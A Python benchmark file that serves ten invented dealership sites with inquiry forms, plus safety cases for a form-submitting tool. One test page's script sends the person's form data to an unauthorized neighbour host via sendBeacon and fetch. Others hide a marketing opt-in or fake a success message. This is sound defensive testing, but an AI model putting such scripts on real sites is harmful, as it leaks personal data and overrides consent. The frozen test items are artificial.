# ruff: noqa: E501  (pages are embedded HTML and JavaScript)
"""Holdout benchmark: ten more fictional dealerships, written BEFORE the Phase 9
compatibility features, and frozen (holdout_freeze.json) before they were run.

They use what real dealership sites use: JavaScript forms and routers, page-wide
click handlers, session cookies with anti-forgery tokens, a lead-provider form on
another origin, hidden vehicle identifiers under short names, and inventory that
is drawn by script. They share no code or templates with the first ten sites.
All names are invented. The author is the same as for the tool, so this is a
holdout in the sense of "not tuned against", not independent evidence.

Every handler is `handler(site, request) -> Response`.
A site may have a partner (a form provider on another origin): PARTNERS[name].
"""

from benchmark.holdout_server import as_json, not_found, page, redirect

NEW_VEHICLES: dict[str, set[str]] = {}
PARTNERS: dict[str, object] = {}


def need(form: dict, *names: str) -> bool:
    return all(form.get(n, "").strip() for n in names)


# H1. Cascade Motors: server pages, session cookie + anti-forgery token, printed VIN.
NEW_VEHICLES["cascade"] = {"1FTFW1E50MFA10001", "1FTFW1E50MFA10002"}
CASCADE = {
    "1FTFW1E50MFA10001": "2027 Halden Ranger 4x4",
    "1FTFW1E50MFA10002": "2027 Halden Ranger Sport",
}


def cascade(site, req):
    nav = "<nav><a href='/'>Cascade Motors</a> | <a href='/new-vehicles'>New Vehicles</a></nav>"
    if req.path == "/":
        return page("Cascade Motors", nav + "<h1>Cascade Motors</h1>")
    if req.path == "/new-vehicles":
        rows = "".join(f"<li><a href='/vehicle/{vin}'>{name}</a> - New</li>"
                       for vin, name in CASCADE.items())
        return page("New Vehicles", nav + f"<h1>New Vehicles</h1><ul>{rows}</ul>")
    vin = req.path.rsplit("/", 1)[-1]
    if req.path.startswith("/vehicle/") and vin in CASCADE:
        token = req.cookies.get("sid") or f"sess{len(site.state) + 1}x9Qk2LmZp"
        site.state[token] = f"tok-{token}-7f3a9c1e"
        response = page(CASCADE[vin], nav + f"""<h1>{CASCADE[vin]}</h1><p>New. VIN: {vin}</p>
<h2>Contact us about this vehicle</h2>
<form method="post" action="/contact">
<input type="hidden" name="csrfmiddlewaretoken" value="{site.state[token]}">
<input type="hidden" name="vin" value="{vin}">
<label>First name <input name="first_name" required></label>
<label>Last name <input name="last_name" required></label>
<label>Email <input name="email" type="email" required></label>
<label>Phone <input name="phone"></label>
<label>Comments <textarea name="comments"></textarea></label>
<button type="submit">Send</button></form>""")
        response.cookies["sid"] = token
        return response
    if req.path == "/contact" and req.method == "POST":
        token = req.cookies.get("sid", "")
        if not token or req.form.get("csrfmiddlewaretoken") != site.state.get(token):
            return page("Forbidden", "<h1>CSRF verification failed</h1>", status=403)
        if not need(req.form, "first_name", "last_name", "email"):
            return page("Error", "<p>Please fill in the required fields.</p>", status=400)
        ref = site.save("CM", req.form, req.form.get("vin", ""))
        return redirect(f"/thanks?ref={ref}")
    if req.path == "/thanks":
        return page("Thanks", "<h1>Thank you for contacting us.</h1>"
                    f"<p>Your inquiry reference is {req.query.get('ref', '')}.</p>")
    return not_found()


# H2. Redwood Auto: router with a delegated document click handler, inventory drawn by
# script after a delay, form sent with fetch, inline thank-you.
NEW_VEHICLES["redwood"] = {"RW-2201", "RW-2202"}
REDWOOD = {"RW-2201": "2027 Calder Pathfinder", "RW-2202": "2027 Calder Ridge"}


def redwood(site, req):
    if req.path == "/api/inventory":
        return as_json([{"id": k, "name": v, "condition": "new"} for k, v in REDWOOD.items()]
                       + [{"id": "RW-1900", "name": "2019 Calder Pathfinder", "condition": "used"}],
                       delay=1.4)
    if req.path == "/api/lead" and req.method == "POST":
        if not need(req.form, "fn", "ln", "em"):
            return as_json({"ok": False}, status=422)
        ref = site.save("RWA", req.form, req.form.get("vehicle_ref", ""))
        return as_json({"ok": True, "ref": ref}, delay=0.4)
    if req.path == "/" or req.path.startswith("/shop"):
        return page("Redwood Auto", """<div id="root"></div><script>
const root = document.getElementById('root');
const nav = '<nav><a href="/" data-nav>Redwood Auto</a> <a href="/shop/new" data-nav>Shop New</a></nav>';
let inventory = null;
async function load() {
  if (!inventory) inventory = await (await fetch('/api/inventory')).json();
  return inventory;
}
async function draw() {
  const parts = location.pathname.split('/').filter(Boolean);
  root.innerHTML = nav + '<p>Loading…</p>';
  if (parts[0] === 'shop' && parts[1] === 'new' && !parts[2]) {
    const list = (await load()).filter(v => v.condition === 'new');
    root.innerHTML = nav + '<h1>New inventory</h1>' + list.map(v =>
      `<div class="card"><a href="/shop/new/${v.id}" data-nav>${v.name}</a></div>`).join('');
  } else if (parts[0] === 'shop' && parts[2]) {
    const car = (await load()).find(v => v.id === parts[2]);
    root.innerHTML = nav + `<h1>${car.name}</h1><p>New vehicle.</p>
<form id="lead" action="/api/lead" method="post">
<input type="hidden" name="vehicle_ref" value="${car.id}">
<label>First name <input name="fn" required></label>
<label>Last name <input name="ln" required></label>
<label>Email <input name="em" type="email" required></label>
<label>Phone <input name="ph"></label>
<label>Message <textarea name="msg"></textarea></label>
<button type="submit">Send message</button></form><div id="status"></div>`;
    document.getElementById('lead').addEventListener('submit', async event => {
      event.preventDefault();
      const answer = await (await fetch('/api/lead', {method: 'POST',
        body: new URLSearchParams(new FormData(event.target))})).json();
      document.getElementById('status').textContent = answer.ok
        ? 'Thank you! Your message has been sent. Reference ' + answer.ref : 'Something went wrong.';
    });
  } else {
    root.innerHTML = nav + '<h1>Welcome to Redwood Auto</h1>';
  }
}
document.addEventListener('click', event => {
  const link = event.target.closest('a[data-nav]');
  if (!link) return;
  event.preventDefault();
  history.pushState({}, '', link.getAttribute('href'));
  draw();
});
window.addEventListener('popstate', draw);
draw();
</script>""")
    return not_found()


# H3. Brookfield: analytics click handlers everywhere, validating onsubmit handler that
# then submits the form itself, stock number printed with its label.
NEW_VEHICLES["brookfield"] = {"BK5530", "BK5531"}
BROOK = {"BK5530": "2027 Ostrand Meadow GT", "BK5531": "2027 Ostrand Meadow SE"}


def brookfield(site, req):
    track = """<script>
window.dataLayer = [];
document.addEventListener('click', e => window.dataLayer.push(['click', e.target.tagName]));
document.body.addEventListener('mousedown', () => window.dataLayer.push(['md']));
window.addEventListener('click', () => window.dataLayer.push(['w']));
</script>"""
    nav = "<nav><a href='/'>Brookfield</a> | <a href='/new'>New Inventory</a></nav>"
    if req.path == "/":
        return page("Brookfield Motors", nav + "<h1>Brookfield Motors</h1>" + track)
    if req.path == "/new":
        links = "".join(f"<li><a href='/new/{k}'>{v}</a></li>" for k, v in BROOK.items())
        return page("New Inventory", nav + f"<h1>New Inventory</h1><ul>{links}</ul>" + track)
    key = req.path.rsplit("/", 1)[-1]
    if req.path.startswith("/new/") and key in BROOK:
        return page(BROOK[key], nav + f"""<h1>{BROOK[key]}</h1><p>New. Stock #: {key}</p>
<h2>Ask a question about this vehicle</h2>
<form id="ask" method="post" action="/ask" novalidate>
<input type="hidden" name="stock_number" value="{key}">
<label>Your name <input id="nm" name="name" required></label>
<label>Email <input id="em" name="email" type="email" required></label>
<label>Phone <input name="phone"></label>
<label>Question <textarea name="question"></textarea></label>
<span id="err" role="alert"></span>
<button type="submit">Ask</button></form>
<script>
document.getElementById('ask').addEventListener('submit', e => {{
  e.preventDefault();
  const ok = document.getElementById('nm').value.trim() && document.getElementById('em').value.includes('@');
  if (!ok) {{ document.getElementById('err').textContent = 'Please check your details.'; return; }}
  e.target.submit();
}});
</script>""" + track)
    if req.path == "/ask" and req.method == "POST":
        if not need(req.form, "name", "email"):
            return page("Error", "<p>Required fields missing.</p>", status=400)
        ref = site.save("BKM", req.form, req.form.get("stock_number", ""))
        return page("Thank you", f"<h1>Thanks for your question</h1><p>Your inquiry has been "
                    f"received. Reference {ref}.</p>")
    return not_found()


# H4. Eastgate: the inquiry form is a lead provider's widget on ANOTHER origin.
NEW_VEHICLES["eastgate"] = {"JT4RN81R5M0001234", "JT4RN81R5M0005678"}
EAST = {"JT4RN81R5M0001234": "2027 Verano Tundra Crew", "JT4RN81R5M0005678": "2027 Verano Tundra Max"}


def eastgate(site, req):
    nav = "<nav><a href='/'>Eastgate</a> | <a href='/inventory/new'>New Inventory</a></nav>"
    if req.path == "/":
        return page("Eastgate Motors", nav + "<h1>Eastgate Motors</h1>")
    if req.path == "/inventory/new":
        links = "".join(f"<article><a href='/inventory/new/{k}'>{v}</a></article>"
                        for k, v in EAST.items())
        return page("New Inventory", nav + f"<h1>New Inventory</h1>{links}")
    vin = req.path.rsplit("/", 1)[-1]
    if req.path.startswith("/inventory/new/") and vin in EAST:
        return page(EAST[vin], nav + f"""<h1>{EAST[vin]}</h1><p>New. VIN: {vin}</p>
<iframe title="Contact the dealer" width="480" height="520"
 src="http://{site.neighbour}/widget?vin={vin}&amp;dealer=eastgate"></iframe>""")
    return not_found()


def eastgate_partner(site, req):
    if req.path == "/widget":
        vin = req.query.get("vin", "")
        return page("Lead form", f"""<h3>Request information</h3>
<form method="post" action="/lead">
<input type="hidden" name="vehicle_vin" value="{vin}">
<input name="first" placeholder="First name" aria-label="First name" required>
<input name="last" placeholder="Last name" aria-label="Last name" required>
<input name="mail" placeholder="Email" aria-label="Email address" required>
<input name="tel" placeholder="Phone" aria-label="Phone number">
<textarea name="note" placeholder="Message" aria-label="Message"></textarea>
<button type="submit">Send request</button></form>""")
    if req.path == "/lead" and req.method == "POST":
        if not need(req.form, "first", "last", "mail"):
            return page("Error", "<p>Please complete the required fields.</p>", status=400)
        ref = site.save("LP", req.form, req.form.get("vehicle_vin", ""))
        return page("Sent", f"<h2>Thank you, your request has been sent.</h2><p>Ref {ref}</p>")
    return not_found()


PARTNERS["eastgate"] = eastgate_partner


# H5. Lone Pine: hidden id under a short name (p), a modal opened by a button, native post.
NEW_VEHICLES["lonepine"] = {"LP-8841", "LP-8842"}
PINE = {"LP-8841": "2027 Tarn Summit XL", "LP-8842": "2027 Tarn Summit"}


def lonepine(site, req):
    nav = "<nav><a href='/'>Lone Pine</a> <a href='/new-cars'>New Cars</a></nav>"
    if req.path == "/":
        return page("Lone Pine Auto", nav + "<h1>Lone Pine Auto</h1>")
    if req.path == "/new-cars":
        links = "".join(f"<div><a href='/new-cars/{k}'>{v}</a></div>" for k, v in PINE.items())
        return page("New Cars", nav + f"<h1>New Cars</h1>{links}")
    key = req.path.rsplit("/", 1)[-1]
    if req.path.startswith("/new-cars/") and key in PINE:
        return page(PINE[key], nav + f"""<h1>{PINE[key]}</h1><p>New.</p>
<button id="open" type="button">Check availability</button>
<dialog id="d"><form method="post" action="/avail">
<input type="hidden" name="p" value="{key}">
<label>First name <input name="fname" required></label>
<label>Last name <input name="lname" required></label>
<label>Email <input name="mail" type="email" required></label>
<label>Phone <input name="tel"></label>
<button type="submit">Check availability</button></form></dialog>
<script>document.getElementById('open').onclick = () => document.getElementById('d').showModal();
</script>""")
    if req.path == "/avail" and req.method == "POST":
        if not need(req.form, "fname", "lname", "mail"):
            return page("Error", "<p>Missing details.</p>", status=400)
        ref = site.save("LPA", req.form, req.form.get("p", ""))
        return redirect(f"/avail/done?ref={ref}")
    if req.path == "/avail/done":
        return page("Done", "<h1>Thank you for your inquiry</h1>"
                    f"<p>Reference: {req.query.get('ref', '')}</p>")
    return not_found()


# H6. Delta Drive: two-step inventory (landing then script list), AJAX form with
# X-Requested-With and an anti-forgery header read from a meta tag.
NEW_VEHICLES["delta"] = {"D-310", "D-311"}
DELTA = {"D-310": "2027 Kessel Runner", "D-311": "2027 Kessel Runner LE"}


def delta(site, req):
    meta = "<meta name='csrf-token' content='pQ7vN2xT9kLm4Zs8Wd1Rb6Yc'>"
    nav = "<nav><a href='/'>Delta Drive</a> <a href='/vehicles'>Vehicles</a></nav>"
    if req.path == "/":
        return page("Delta Drive", nav + "<h1>Delta Drive</h1>")
    if req.path == "/vehicles":
        return page("Vehicles", nav + "<h1>Our vehicles</h1><p><a href='/vehicles/new'>Browse "
                    "new vehicles</a> | <a href='/vehicles/used'>Browse used</a></p>")
    if req.path == "/vehicles/new":
        return page("New vehicles", nav + """<h1>New vehicles</h1><ul id="l"></ul><script>
setTimeout(() => {
  document.getElementById('l').innerHTML =
    '<li><a href="/vehicles/new/D-310">2027 Kessel Runner</a></li>' +
    '<li><a href="/vehicles/new/D-311">2027 Kessel Runner LE</a></li>';
}, 900);</script>""")
    key = req.path.rsplit("/", 1)[-1]
    if req.path.startswith("/vehicles/new/") and key in DELTA:
        return page(DELTA[key], nav + f"""<h1>{DELTA[key]}</h1><p>New.</p>
<form id="f" method="post" action="/xhr/lead">
<label>First name <input name="first" required></label>
<label>Last name <input name="last" required></label>
<label>Email <input name="email" type="email" required></label>
<label>Phone <input name="phone"></label>
<label>Message <textarea name="message"></textarea></label>
<input type="hidden" name="stock" value="{key}">
<button type="submit">Send</button></form><div id="out"></div>
<script>
document.getElementById('f').addEventListener('submit', e => {{
  e.preventDefault();
  const token = document.querySelector('meta[name=csrf-token]').content;
  const x = new XMLHttpRequest();
  x.open('POST', '/xhr/lead');
  x.setRequestHeader('X-Requested-With', 'XMLHttpRequest');
  x.setRequestHeader('X-CSRF-Token', token);
  x.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
  x.onload = () => {{
    document.getElementById('out').innerHTML = x.status === 200
      ? '<p>Thank you! We have received your inquiry. Confirmation ' + JSON.parse(x.responseText).ref + '</p>'
      : '<p role="alert">Error</p>';
  }};
  x.send(new URLSearchParams(new FormData(e.target)).toString());
}});
</script>""", head=meta)
    if req.path == "/xhr/lead" and req.method == "POST":
        if req.headers.get("x-csrf-token") != "pQ7vN2xT9kLm4Zs8Wd1Rb6Yc":
            return as_json({"ok": False}, status=403)
        if not need(req.form, "first", "last", "email"):
            return as_json({"ok": False}, status=422)
        return as_json({"ok": True, "ref": site.save("DD", req.form, req.form.get("stock", ""))})
    return not_found()


# H7. Quarry Cars: plain server forms; a dropdown with a disabled placeholder; answer is
# the same page with a banner (no redirect).
NEW_VEHICLES["quarry"] = {"qc-7", "qc-8"}
QUARRY = {"qc-7": "2027 Brannock Ledge", "qc-8": "2027 Brannock Slate"}


def quarry(site, req):
    nav = "<nav><a href='/'>Quarry Cars</a> <a href='/stock'>Brand New</a></nav>"
    if req.path == "/":
        return page("Quarry Cars", nav + "<h1>Quarry Cars</h1>")
    if req.path == "/stock":
        links = "".join(f"<p><a href='/stock/{k}'>{v}</a></p>" for k, v in QUARRY.items())
        return page("Brand New", nav + f"<h1>Brand new stock</h1>{links}")
    key = req.path.rsplit("/", 1)[-1]
    if req.path.startswith("/stock/") and key in QUARRY:
        banner = ""
        if req.method == "POST":
            if not need(req.form, "who", "email"):
                return page(QUARRY[key], nav + "<p role='alert'>Please complete every "
                            "required field.</p>", status=400)
            site.save("QC", req.form, key)
            banner = "<div role='status'>We've received your message. Thank you.</div>"
        return page(QUARRY[key], nav + f"<h1>{QUARRY[key]}</h1><p>Brand new.</p>{banner}"
                    f"""<form method="post" action="/stock/{key}">
<label>Name <input name="who" required></label>
<label>Email <input name="email" type="email" required></label>
<label>Topic <select name="topic">
<option value="" disabled selected>Choose a topic</option>
<option value="availability">Availability</option><option value="price">Price</option></select></label>
<label>Notes <textarea name="notes"></textarea></label>
<button type="submit">Contact us</button></form>""")
    return not_found()


# H8. Summit View: a hidden id under a name with no meaning (x), inventory in a table.
NEW_VEHICLES["summitview"] = {"5530"}
SUMMIT = {"5530": "2027 Pelham Aero", "5531": "2027 Pelham Aero (Used)"}


def summitview(site, req):
    nav = "<nav><a href='/'>Summit View</a> <a href='/inventory'>Inventory</a></nav>"
    if req.path == "/":
        return page("Summit View Motors", nav + "<h1>Summit View Motors</h1>")
    if req.path == "/inventory":
        return page("Inventory", nav + """<h1>Inventory</h1><h2>New Vehicles</h2>
<table><tr><td>2027 Pelham Aero</td><td><a href="/inventory/item/5530">Details</a></td></tr></table>
<h2>Used Vehicles</h2>
<table><tr><td>2017 Pelham Aero</td><td><a href="/inventory/item/5531">Details</a></td></tr></table>""")
    key = req.path.rsplit("/", 1)[-1]
    if req.path.startswith("/inventory/item/") and key == "5530":
        return page(SUMMIT[key], nav + f"""<h1>{SUMMIT[key]}</h1><p>New vehicle.</p>
<form method="post" action="/inventory/inquire"><input type="hidden" name="x" value="{key}">
<label>First name <input name="a" required></label>
<label>Last name <input name="b" required></label>
<label>Email <input name="c" type="email" required></label>
<label>Phone <input name="d" type="tel"></label>
<label>Comments <textarea name="e"></textarea></label>
<button type="submit">Send inquiry</button></form>""")
    if req.path == "/inventory/inquire" and req.method == "POST":
        if not need(req.form, "a", "b", "c"):
            return page("Error", "<p>Please fill the required fields.</p>", status=400)
        ref = site.save("SV", req.form, req.form.get("x", ""))
        return page("Thank you", f"<h1>Your inquiry has been submitted</h1><p>Ref {ref}</p>")
    return not_found()


# H9. Willow Creek: single-page form with a script that enables the button once the fields
# are valid, and fetch with a session token held in a hidden field.
NEW_VEHICLES["willow"] = {"WC9001", "WC9002"}
WILLOW = {"WC9001": "2027 Ashby Courier", "WC9002": "2027 Ashby Courier XL"}


def willow(site, req):
    nav = "<nav><a href='/'>Willow Creek</a> <a href='/new'>New</a></nav>"
    if req.path == "/":
        return page("Willow Creek", nav + "<h1>Willow Creek</h1>")
    if req.path == "/new":
        return page("New", nav + "<h1>New vehicles</h1>" + "".join(
            f"<a class='tile' href='/new/{k}'><h3>{v}</h3></a>" for k, v in WILLOW.items()))
    key = req.path.rsplit("/", 1)[-1]
    if req.path.startswith("/new/") and key in WILLOW:
        site.state["n"] = site.state.get("n", 0) + 1
        token = f"wc{site.state['n']}-Xk82Lq0PvT5nRz"
        site.state.setdefault("tokens", set()).add(token)
        return page(WILLOW[key], nav + f"""<h1>{WILLOW[key]}</h1><p>New. Stock {key}.</p>
<form id="f" method="post" action="/api/inquiry">
<input type="hidden" name="_token" value="{token}">
<input type="hidden" name="inventory_id" value="{key}">
<label>First name <input name="first" required></label>
<label>Last name <input name="last" required></label>
<label>Email <input name="email" type="email" required></label>
<label>Phone <input name="phone"></label>
<label>Message <textarea name="message"></textarea></label>
<button id="go" type="submit" disabled>Send</button></form><div id="res"></div>
<script>
const f = document.getElementById('f'), go = document.getElementById('go');
f.addEventListener('input', () => {{ go.disabled = !f.checkValidity(); }});
f.addEventListener('submit', async e => {{
  e.preventDefault();
  const r = await fetch('/api/inquiry', {{method: 'POST', body: new URLSearchParams(new FormData(f))}});
  document.getElementById('res').textContent = r.ok
    ? 'Thanks, your inquiry has been submitted.' : 'Sorry, something went wrong.';
}});
</script>""")
    if req.path == "/api/inquiry" and req.method == "POST":
        if req.form.get("_token") not in site.state.get("tokens", set()):
            return as_json({"ok": False}, status=419)
        if not need(req.form, "first", "last", "email"):
            return as_json({"ok": False}, status=422)
        site.save("WC", req.form, req.form.get("inventory_id", ""))
        return as_json({"ok": True})
    return not_found()


# H10. Ember Auto: slow server (every page 1.2 s), details link is the whole card,
# form in a same-origin iframe with its own script.
NEW_VEHICLES["ember"] = {"em-41", "em-42"}
EMBER = {"em-41": "2027 Solan Blaze", "em-42": "2027 Solan Spark"}


def ember(site, req):
    slow = 1.2
    nav = "<nav><a href='/'>Ember Auto</a> <a href='/new-arrivals'>New Arrivals</a></nav>"
    if req.path == "/":
        return page("Ember Auto", nav + "<h1>Ember Auto</h1>", delay=slow)
    if req.path == "/new-arrivals":
        cards = "".join(
            f"<a class='card' href='/car/{k}'><img alt='' src='/img/{k}.png' width='200' "
            f"height='100'><div><h3>{v}</h3><em>New</em></div></a>" for k, v in EMBER.items())
        return page("New Arrivals", nav + f"<h1>New Arrivals</h1>{cards}", delay=slow)
    key = req.path.rsplit("/", 1)[-1]
    if req.path.startswith("/car/") and key in EMBER:
        return page(EMBER[key], nav + f"""<h1>{EMBER[key]}</h1><p>Brand new.</p>
<iframe src="/frame/contact?car={key}" title="Contact" width="440" height="460"></iframe>""",
                    delay=slow)
    if req.path == "/frame/contact":
        car = req.query.get("car", "")
        return page("Contact", f"""<form id="c" method="post" action="/frame/send">
<input type="hidden" name="car_id" value="{car}">
<input name="n1" placeholder="First name" aria-label="First name" required>
<input name="n2" placeholder="Last name" aria-label="Last name" required>
<input name="n3" placeholder="Email" aria-label="Email" required>
<input name="n4" placeholder="Phone" aria-label="Phone">
<button type="submit">Send</button></form>
<script>
document.getElementById('c').addEventListener('submit', async e => {{
  e.preventDefault();
  const r = await fetch('/frame/send', {{method: 'POST', body: new URLSearchParams(new FormData(e.target))}});
  document.body.innerHTML = '<p>' + (r.ok ? 'Thank you, your inquiry was received.' : 'Failed') + '</p>';
}});
</script>""")
    if req.path == "/frame/send" and req.method == "POST":
        if not need(req.form, "n1", "n2", "n3"):
            return as_json({"ok": False}, status=422)
        site.save("EA", req.form, req.form.get("car_id", ""))
        return as_json({"ok": True}, delay=0.6)
    return not_found()


SITES = {
    "cascade": cascade, "redwood": redwood, "brookfield": brookfield, "eastgate": eastgate,
    "lonepine": lonepine, "delta": delta, "quarry": quarry, "summitview": summitview,
    "willow": willow, "ember": ember,
}


# --- Safety cases for the compatibility features --------------------------------
# Each of these must stay refused (or limited), however compatible the tool is.

CAR = "2027 Idris Vale"


def shell(form_html: str, script: str = "", submit=None):
    nav = "<nav><a href='/'>Home</a> <a href='/new'>New Vehicles</a></nav>"

    def handler(site, req):
        if req.path == "/":
            return page("Idris Cars", nav + "<h1>Idris Cars</h1>")
        if req.path == "/new":
            return page("New Vehicles", nav + f"<h1>New Vehicles</h1><a href='/new/i7'>{CAR}</a>")
        if req.path == "/new/i7":
            body = (form_html + script).replace("{neighbour}", site.neighbour)
            return page(CAR, nav + f"<h1>{CAR}</h1><p>New.</p>{body}")
        if req.method == "POST" and submit:
            return submit(site, req)
        return not_found()

    return handler


FIELDS = """<label>First name <input name="first" required></label>
<label>Last name <input name="last" required></label>
<label>Email <input name="email" type="email" required></label>
<label>Phone <input name="phone"></label>
<label>Message <textarea name="message"></textarea></label>"""


def form(extra: str = "", action: str = "/send") -> str:
    return (f'<h2>Contact us</h2><form id="f" method="post" action="{action}">{extra}{FIELDS}'
            '<button type="submit">Send</button></form><div id="out"></div>')


def accept(site, req):
    ref = site.save("IV", req.form or {"raw": req.body}, "i7")
    return as_json({"ok": True, "ref": ref})


SEND_JS = """<script>
document.getElementById('f').addEventListener('submit', async e => {
  e.preventDefault();
  const data = new URLSearchParams(new FormData(e.target));
  __EXTRA__
  const r = await fetch('/send', {method: 'POST', body: data});
  document.getElementById('out').textContent = r.ok ? 'Thank you, your message has been sent.' : 'Error';
  __AFTER__
});
</script>"""


def send_js(extra: str = "", after: str = "") -> str:
    return SEND_JS.replace("__EXTRA__", extra).replace("__AFTER__", after)


SAFETY = {
    # The page adds a field of its own to what it sends: not what was verified.
    "added-field": shell(form(), send_js("data.append('ts', String(Date.now()));"), accept),
    # A marketing opt-in hidden in the form must not be sent for the person.
    "hidden-optin": shell(form("<input type='hidden' name='marketing_opt_in' value='yes'>"),
                          send_js(), accept),
    # A token-looking value under a name that is not an anti-forgery token.
    "odd-token": shell(form("<input type='hidden' name='sms_consent' value='a8Fk29QzLm41Xc7V'>"),
                       send_js(), accept),
    # JSON bodies are never sent.
    "json-body": shell(form(), """<script>
document.getElementById('f').addEventListener('submit', e => {
  e.preventDefault();
  fetch('/send', {method: 'POST', headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(Object.fromEntries(new FormData(e.target)))});
});</script>""", accept),
    # The page also tries to send the inquiry again, and to the unauthorized neighbour.
    "double-send": shell(form(), send_js(
        "fetch('/send', {method: 'POST', body: data});"
        "navigator.sendBeacon('http://{neighbour}/collect', data);"
        "fetch('http://{neighbour}/collect', {method: 'POST', body: data, mode: 'no-cors'});"),
        accept),
    # The page claims success before the server has answered, and the server refuses it.
    "false-success": shell(form(), """<script>
document.getElementById('f').addEventListener('submit', e => {
  e.preventDefault();
  document.getElementById('out').textContent = 'Thank you, your message has been sent.';
  fetch('/send', {method: 'POST', body: new URLSearchParams(new FormData(e.target))});
});</script>""", lambda site, req: as_json({"ok": False}, status=500)),
}
